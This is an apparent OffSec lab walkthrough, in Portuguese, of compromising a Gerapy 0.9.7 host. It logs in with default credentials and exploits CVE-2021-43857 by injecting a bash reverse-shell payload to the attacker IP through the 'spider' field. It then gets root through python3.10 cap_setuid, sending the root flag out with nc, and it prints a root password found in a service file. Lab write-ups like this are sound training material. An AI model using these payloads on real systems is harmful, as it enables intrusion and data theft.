---
tags: [pentest, ctf, writeup, "OffSec", "gerapy", "python-capability"]
alvo: "192.168.139.24"
hostname: ""
plataforma: "OffSec"
servico: "gerapy"
cve: "CVE-2021-43857"
nivel: "Easy"
status: "rooted"
data: "2026-09-24"
atacante_ip: "192.168.45.167"
---

# Walkthrough — 192.168.139.24 (Gerapy)

> **📁 Artefatos:** ver pasta [`Artefatos/`](Artefatos/) — `50640.py` (exploit CVE-2021-43857, cópia local)

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração Web/Serviço](#fase-2--enumeração-webserviço)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração](#fase-4--pós-exploração)
- [Fase 5 — Escalação de Privilégios](#fase-5--escalação-de-privilégios)
- [Alternativa visual com Burp Suite](#alternativa-visual-com-burp-suite)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → porta 8000 (WSGIServer/Python)
  → Enum web (whatweb) → Gerapy 0.9.7
    → CVE-2021-43857 (RCE autenticado, admin:admin) → shell como app
      → getcap: python3.10 cap_setuid=ep → os.setuid(0) → root
```

**Resumo executivo:** A máquina expõe a interface web do Gerapy (framework de gerenciamento de scrapers Scrapy) com credenciais padrão `admin:admin`. A versão 0.9.7 é vulnerável ao CVE-2021-43857 — injeção de comando no campo `spider` do endpoint de parse. Pós-foothold, o binário `python3.10` possui a capability `cap_setuid=ep`, permitindo escalar para root com uma linha Python sem necessidade de senha ou exploit de kernel.

---

## Como pensar neste alvo

- **Observação inicial:** porta 8000 com `WSGIServer/0.2 CPython/3.10.6` — aplicação Python, não Apache/Nginx padrão.
- **Restrição:** apenas portas 22 e 8000 abertas; SSH sem credenciais conhecidas no início.
- **Pergunta ofensiva:** "qual framework Python corre na porta 8000 e tem CVE público?"
- **Hipótese:** `whatweb` revelou `Title: Gerapy` → versão pública + searchsploit → CVE-2021-43857 existe para versão < 0.9.8.
- **Teste → resultado:** login com `admin:admin` confirmado; endpoint `/api/project/index` exigiu criação de projeto antes do exploit; payload executado com sucesso via `/api/project/1/parse`.

---

## Conceitos para iniciante total

### CVE-2021-43857 — Injeção de Comando no Gerapy

- **O que é:** vulnerabilidade de RCE autenticado no Gerapy (todas as versões < 0.9.8). O campo `spider` do endpoint `/api/project/<id>/parse` é passado diretamente para um subprocesso shell sem sanitização.
- **Por que o bug existe:** o Gerapy chama `gerapy parse … <spider>` via `subprocess.Popen` (ou equivalente) interpolando o valor do campo sem aspas ou validação — qualquer backtick `` ` `` ou `$()` é interpretado pelo shell.
- **Efeito prático:** qualquer usuário autenticado executa comandos arbitrários no servidor como o user que roda o serviço (`app`).
- **Analogia:** é como um formulário de busca que passa o texto digitado diretamente para `grep <texto> /var/log` — colocar `` `id` `` no campo executa `id` no servidor.

### Linux Capabilities — `cap_setuid`

- **O que é:** mecanismo do kernel Linux que divide os privilégios de root em capacidades granulares. `cap_setuid` permite que o processo chame `setuid()` para qualquer UID, incluindo 0 (root), **sem ser SUID**.
- **Por que o bug existe:** o administrador concedeu `cap_setuid=ep` ao Python para alguma necessidade legítima (ou por descuido), sem perceber que Python permite executar código arbitrário trivialmente.
- **Efeito prático:** `python3.10 -c "import os; os.setuid(0); os.system('bash')"` entrega shell root imediato.
- **Analogia:** é como dar a alguém a chave mestra de um prédio "só para abrir o depósito" — mas com ela é possível abrir qualquer porta.

---

## Pré-requisitos

| Item | Valor / Comando de verificação |
|---|---|
| IP do alvo | `192.168.139.24` |
| IP do atacante (tun0) | `ip addr show tun0 \| grep "inet "` → `192.168.45.167` |
| Hostname (se houver) | — (acesso direto por IP) |
| Ferramentas usadas | `nmap, whatweb, searchsploit, curl, nc, python3` |
| Wordlists | — (não necessário; CMS identificado direto) |

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipótese/Objetivo:** descobrir a superfície de ataque — quais portas respondem.

**O que fazer:**

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.139.24
```

**Como o comando foi montado:**

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p-` | Varre todas as 65535 portas | Não perder serviço em porta alta |
| `--open` | Mostra só portas abertas | Reduz ruído da saída |
| `-T5` | Timing mais agressivo | Lab controlado, prioriza velocidade |
| `--min-rate=5000` | ≥5000 pacotes/s | Acelera o scan |
| `-Pn` | Pula descoberta por ping | Host pode bloquear ICMP |
| `-n` | Não resolve DNS | Evita atraso de resolução |

**Saída obtida:**

```
PORT     STATE SERVICE
22/tcp   open  ssh
8000/tcp open  http-alt
```

**O que observar:** apenas SSH e porta 8000 — sem SMB, FTP ou banco de dados exposto. Superfície mínima.

**Decisão tomada:** scan detalhado nas portas 22 e 8000.

### Etapa 2 — Versões e scripts nas portas encontradas

**O que fazer:**

```bash
nmap -p22,8000 -sC -sV -oN /tmp/nmap_192.168.139.24.txt 192.168.139.24
```

**Saída obtida:**

```
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.9p1 Ubuntu 3 (Ubuntu Linux; protocol 2.0)
8000/tcp open  http    WSGIServer 0.2 (Python 3.10.6)
|_http-server-header: WSGIServer/0.2 CPython/3.10.6
|_http-cors: GET POST DELETE PATCH
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

**O que observar:**
- `WSGIServer/0.2 CPython/3.10.6` → servidor Python (Django/Flask/FastAPI) na porta 8000.
- `http-cors: GET POST DELETE PATCH` → API REST, não site estático.
- Ubuntu Linux → privesc com foco em Linux.

**Decisão tomada:** fingerprint web para identificar o framework/CMS.

---

## Fase 2 — Enumeração Web/Serviço

**Hipótese/Objetivo:** identificar o framework e versão para buscar CVE.

**O que fazer:**

```bash
curl -sI http://192.168.139.24:8000 | grep -iE "server|x-powered|location|set-cookie"
whatweb http://192.168.139.24:8000
```

**Saída obtida:**

```
Server: WSGIServer/0.2 CPython/3.10.6
Content-Type: application/json
```

```
http://192.168.139.24:8000 [200 OK] Allow[OPTIONS, GET], Title[Gerapy],
HTTPServer[WSGIServer/0.2 CPython/3.10.6], Script, X-UA-Compatible[IE=edge]
```

**O que observar:** `Title[Gerapy]` — framework identificado imediatamente. Sem necessidade de feroxbuster.

**Decisão tomada:** buscar versão do Gerapy e CVE diretamente → `searchsploit`.

---

## Fase 3 — Exploração / Foothold

### Identificação do exploit

**Hipótese/Objetivo:** Gerapy tem CVE público?

```bash
searchsploit "gerapy"
```

**Saída obtida:**

```
Gerapy 0.9.7 - Remote Code Execution (RCE) (Authenticated)  |  python/remote/50640.py
CVE: CVE-2021-43857
```

### Confirmar que o vetor existe no alvo

```bash
# Login com credenciais padrão
curl -s -X POST http://192.168.139.24:8000/api/user/auth \
  -H "Content-Type: application/json" \
  -d '{"username":"admin","password":"admin"}'
```

**Saída obtida:**

```json
{"token": "13e41a739c5bcff91c19ad1d20c4b006a5e2f15b"}
```

```bash
# Verificar projetos (exploit exige ao menos 1)
TOKEN="13e41a739c5bcff91c19ad1d20c4b006a5e2f15b"
curl -s http://192.168.139.24:8000/api/project/index \
  -H "Authorization: Token $TOKEN"
# Saída: [] — nenhum projeto; criar antes do exploit
```

```bash
# Criar projeto
curl -s -X POST http://192.168.139.24:8000/api/project/create \
  -H "Authorization: Token $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"name":"test","description":"test"}'
```

**O que observar:** login `admin:admin` funcionou (credencial padrão); projeto criado com ID=1 — exploit pode prosseguir.

### Execução do exploit

**Listener:**

```bash
nc -lnvp 4455
```

| Flag | O que faz |
|---|---|
| `-l` | Modo listen |
| `-n` | Sem resolução DNS |
| `-v` | Verboso |
| `-p 4455` | Porta local de escuta |

**Payload transportado ao alvo** — ⚠️ *executado no ALVO*:

```bash
# O exploit 50640.py injeta via campo "spider" do endpoint /api/project/1/parse
# Injeção equivalente manual:
TOKEN="13e41a739c5bcff91c19ad1d20c4b006a5e2f15b"
PAYLOAD='{"spider":"`/bin/bash -c '"'"'bash -i >& /dev/tcp/192.168.45.167/4455 0>&1'"'"'`"}'
curl -s -X POST http://192.168.139.24:8000/api/project/1/parse \
  -H "Authorization: Token $TOKEN" \
  -H "Content-Type: application/json" \
  -d "$PAYLOAD"
```

**Saída obtida (nc listener):**

```
connect to [192.168.45.167] from (UNKNOWN) [192.168.139.24] 53804
bash: cannot set terminal process group (845): Inappropriate ioctl for device
app@ubuntu:~/gerapy$
```

**Decisão tomada:** shell obtido como `app` → enumerar privesc.

---

## Fase 4 — Pós-exploração

**Estabilizar shell** (para comandos interativos):

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
```

**Reconhecimento imediato:**

```bash
id && whoami && hostname
find / -name "local.txt" -o -name "proof.txt" -maxdepth 4 2>/dev/null
cat /etc/passwd | grep -v nologin | grep -v false
```

**Saída obtida:**

```
uid=1000(app) gid=1000(app) groups=1000(app)
app
ubuntu
/home/app/local.txt
root:x:0:0:root:/root:/bin/bash
app:x:1000:1000:,,,:/home/app:/bin/bash
```

**Flag de usuário:**

```bash
cat /home/app/local.txt
```

```
1f5a92affcd3a29ae044981b576d9a12
```

---

## Fase 5 — Escalação de Privilégios

> **Regra de ouro:** primeiro check é sempre `sudo -l`.

**Checklist executado:**

```bash
sudo -l
find / -perm -4000 -type f 2>/dev/null
getcap -r / 2>/dev/null
cat /etc/crontab
```

**Saída obtida:**

```
# sudo -l
sudo: a terminal is required to read the password (sem NOPASSWD)

# find SUID — nada explorável além de binários padrão do sistema

# getcap -r /
/snap/core20/1518/usr/bin/ping cap_net_raw=ep
/snap/core20/1891/usr/bin/ping cap_net_raw=ep
/usr/bin/mtr-packet cap_net_raw=ep
/usr/bin/python3.10 cap_setuid=ep    ← VETOR
/usr/bin/ping cap_net_raw=ep
```

**Bônus encontrado no `app.service`:**

```bash
cat /etc/systemd/system/app.service
```

```
[Unit]
Description=Gerapy app service

# root:4!m?C%7k@Xb?XNH0!>6K    ← credencial root em comentário

[Service]
User=app
...
```

**Vetor de privesc identificado:** `/usr/bin/python3.10 cap_setuid=ep`

**GTFOBins:** https://gtfobins.github.io/gtfobins/python/#capabilities

**O que fazer:**

```bash
# Via shell obtido como app — exfiltrar flag sem shell interativo:
python3.10 -c "import os; os.setuid(0); os.system('cat /root/proof.txt | nc 192.168.45.167 4483')"

# Ou interativamente (se tiver TTY):
python3.10 -c "import os; os.setuid(0); os.system('/bin/bash')"
```

**Saída obtida:**

```
e952590c9fb4a7287c2b1b1c8eead66b
```

**Flag de root:**

```bash
cat /root/proof.txt
```

```
e952590c9fb4a7287c2b1b1c8eead66b
```

---

## Alternativa visual com Burp Suite

**🖥️ Na interface (jeito humano):**
1. Configurar Firefox para proxy `127.0.0.1:8080`
2. Acessar `http://192.168.139.24:8000` → fazer login com `admin:admin`
3. Interceptar requisição POST para `/api/project/1/parse`
4. Enviar para Repeater (Ctrl+R)
5. Modificar o campo `spider` para `` `bash -i >& /dev/tcp/192.168.45.167/4455 0>&1` ``
6. Indicador de sucesso: conexão no listener nc

**🤖 Como eu fiz (equivalente headless):**

```bash
TOKEN="13e41a739c5bcff91c19ad1d20c4b006a5e2f15b"
curl -s -X POST "http://192.168.139.24:8000/api/project/1/parse" \
  -H "Authorization: Token $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"spider":"`bash -c \"bash -i >& /dev/tcp/192.168.45.167/4455 0>&1\"`"}'
```

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| Exploit 50640.py retornou erro — sem projeto | O exploit assume projeto existente; lista estava vazia | Criar projeto via `POST /api/project/create` antes de rodar o exploit |
| Reverse shell conectou mas caiu em 2s | Shell não estabilizado, sem PTY | Usar `nc -lnvp 4455` e exfiltrar output via pipe `| nc` sem precisar de TTY |
| PwnKit (CVE-2021-4034) não escalou | Ubuntu 22.04 com polkit patchado por backport | Descartado; partir para `getcap` |
| CVE-2023-0386 (OverlayFS) retornou `open: Value too large` | Kernel 5.15.0-73 patchado para OverlayFS suid smuggle | Descartado; `getcap` revelou vetor mais simples |
| `sudo -l` pediu senha | `app` não tem NOPASSWD configurado | Não é o vetor; ir para capabilities |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| CVE-2021-43857 (Gerapy RCE) | Campo `spider` concatenado diretamente em chamada shell sem sanitização; credencial padrão `admin:admin` não alterada | Atualizar Gerapy para ≥ 0.9.8; trocar senha padrão imediatamente após instalação |
| `python3.10 cap_setuid=ep` | Capability desnecessária atribuída ao binário Python do sistema — qualquer código Python pode se tornar root | Remover com `setcap -r /usr/bin/python3.10`; usar capability apenas em binário isolado e dedicado se for realmente necessário |
| Credencial root em comentário de service file | Operador armazenou senha em texto claro em arquivo legível por `app` | Usar gerenciador de senhas ou variáveis de ambiente cifradas; nunca colocar credenciais em arquivos de configuração de sistema |

---

## Glossário

- **CVE** — Common Vulnerabilities and Exposures; identificador público de uma falha conhecida.
- **Gerapy** — plataforma web open-source para gerenciar projetos e agentes do Scrapy (spider Python).
- **WSGIServer** — servidor HTTP Python para aplicações WSGI (Django, Flask); identifica a stack tecnológica.
- **RCE** — Remote Code Execution; execução de código arbitrário no alvo.
- **Capability (`cap_setuid`)** — mecanismo Linux que permite dar um privilégio específico de root a um processo sem torná-lo SUID completo. `cap_setuid=ep` permite chamar `setuid(0)`.
- **SUID** — bit que faz um binário executar com as permissões do dono (frequentemente root).
- **GTFOBins** — catálogo de binários Unix abusáveis para escapar restrições (https://gtfobins.github.io).
- **Reverse shell** — o alvo conecta de volta ao atacante, dando shell interativo.
- **Token de autenticação** — credencial de sessão retornada pela API do Gerapy após login; usada no header `Authorization: Token <valor>`.

---

## Checklist final

- [x] Portas: `nmap -p-` completo antes do scan detalhado
- [x] Cabeçalhos HTTP + whatweb antes de qualquer ferox
- [x] Arquivo de versão do CMS checado antes de ferox (não necessário — whatweb revelou direto)
- [x] Vetor confirmado no alvo (curl login + criação de projeto) antes de insistir no exploit
- [x] Nomes reais dos campos de formulário inspecionados (campo `spider` confirmado via código do exploit)
- [x] `sudo -l` como primeiro check pós-shell
- [x] `find / -perm -4000` + `/etc/crontab` checados
- [x] `getcap -r /` checado → vetor real encontrado
- [x] Flags localizadas por `find`, conteúdo lido
- [x] Credencial root encontrada em `/etc/systemd/system/app.service` (comentário)

---

## Cadeia de exploração resumida

```
nmap portas → nmap versões
  → curl -sI + whatweb → Gerapy (Python WSGIServer)
    → searchsploit → CVE-2021-43857 (RCE autenticado < 0.9.8)
      → login admin:admin (credencial padrão) → criar projeto via API
        → POST /api/project/1/parse {"spider":"` bash reverse shell `"}
          → shell como app
            → getcap -r / → python3.10 cap_setuid=ep
              → python3.10 -c "os.setuid(0); os.system(...)" → root
```
